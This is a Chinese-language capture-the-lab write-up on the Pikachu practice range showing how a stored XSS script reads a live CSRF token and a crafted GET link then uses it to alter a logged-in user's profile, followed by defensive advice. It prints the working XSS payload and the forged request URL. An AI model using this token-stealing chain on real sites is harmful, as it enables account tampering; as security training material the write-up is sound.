---
title: "Pikachu 靶场：存储型 XSS + CSRF Token 复合攻击链实验"
description: "利用存储型 XSS 读取页面实时 CSRF Token，并携带 Token 完成 CSRF 修改操作的复合攻击链实验记录"
tags:
  - XSS
  - CSRF
  - Pikachu
  - Web安全
category: "Web安全实验"
---

# Pikachu 靶场：存储型 XSS + CSRF Token 复合攻击链实验

## 一、实验简介

普通 CSRF 攻击在服务端增加随机 Token 校验后无法直接利用，攻击者无法猜测受害者实时 Token。本实验利用**存储型 XSS**，在受害者浏览器中读取页面内的 CSRF Token，再携带获取到的 Token 完成 CSRF 修改操作，实现复合攻击。

靶场：Pikachu
环境：PHPStudy + MySQL + phpMyAdmin

## 二、漏洞原理

1. **CSRF Token 防护**：修改资料接口校验随机生成的 Token，没有正确 Token 则拒绝修改请求，阻挡简单 CSRF。
2. **存储型 XSS**：后端未对留言输入做 HTML 转义过滤，恶意 JS 存入数据库，受害者访问留言页面时脚本自动在受害者浏览器（同域、携带受害者 Cookie）执行。
3. **攻击链**：XSS 脚本读取页面 → 提取实时 Token → 携带 Token 发起修改请求，绕过 Token 校验。

## 三、前期环境处理

提交长 JS payload 时报错：`Data too long for column 'content' at row 1`
原因：留言表 `content` 字段长度不足。

处理方式：进入 phpMyAdmin，执行 SQL 修改字段类型，解除长度限制

```
ALTER TABLE message MODIFY content TEXT;
```

## 四、实验步骤 & Payload

### 步骤 1：提交存储型 XSS 恶意脚本

进入存储型 XSS 留言页面，提交下面 payload：

```
<script>
fetch("http://127.0.0.1/pikachu/vul/csrf/csrftoken/token_get_edit.php")
.then(res=>res.text())
.then(html=>{
  let reg = html.match(/name="token" value="(\w+)"/);
  if(reg){
    console.log("✅ 拿到token：", reg[1]);
  }else{
    console.log("❌ 没匹配到token");
  }
})
</script>
```

### 步骤 2：获取受害者实时 Token

使用受害者账号 `allen` 保持登录状态，访问留言页面，打开 F12 控制台。
脚本自动执行，输出结果示例：

![xss-csrf-pikachu-2026-12-12-11-31-14](https://cdn.jsdelivr.net/gh/ThatCryptoCod/blog-images@main/img/${mdFileName}/xss-csrf-pikachu-2026-12-12-11-31-14.png)

```
✅ 拿到token： 829816b1cbc462622f579156448
```

### 步骤 3：构造 CSRF 修改请求链接

将拿到的 token 填入请求地址，在 allen 登录状态下访问该链接：

```
http://127.0.0.1/pikachu/vul/csrf/csrftoken/token_get_edit.php?sex=1&phonenum=hacked&add=hacked&email=hacked@test.com&token=829816b1cbc462622f579156448&submit=submit
```

## 五、实验结果

访问构造好的链接后，服务端校验 Token 通过，执行修改操作。
刷新用户资料编辑页面，可见：

- 手机号修改为 `hacked`
- 地址修改为 `hacked`
- 邮箱修改为 `hacked@test.com`
  
![xss-csrf-pikachu-2026-12-12-11-32-03](https://cdn.jsdelivr.net/gh/ThatCryptoCod/blog-images@main/img/${mdFileName}/xss-csrf-pikachu-2026-12-12-11-32-03.png)

攻击链打通：成功借助存储型 XSS 拿到实时 Token，完成带 Token 防护场景下的 CSRF 攻击。

## 六、安全应对方案

1. **防御 XSS（最关键）**：页面输出用户可控内容时进行 HTML 编码，转义 `< > & " '`，不让输入被解析为脚本。
2. **CSP 内容安全策略**：限制页面可执行脚本来源，阻止非信任脚本运行。
3. **Cookie 安全属性**：敏感 Cookie 设置 `HttpOnly`，防止 JS 读取 Cookie。
4. **CSRF 策略加固**：Token 绑定用户会话、缩短 Token 有效期，同时配合 Referer / Origin 校验。
5. **输入过滤**：对留言、评论等提交点做安全校验，不依赖单一黑名单过滤。

## 七、实验总结

该实验证明：CSRF Token 可以抵御普通跨站请求伪造，但如果网站同时存在 XSS 漏洞，Token 依然可能被窃取。安全防护不能只单独部署 CSRF 防护，需要配套 XSS 防御形成整体防护体系。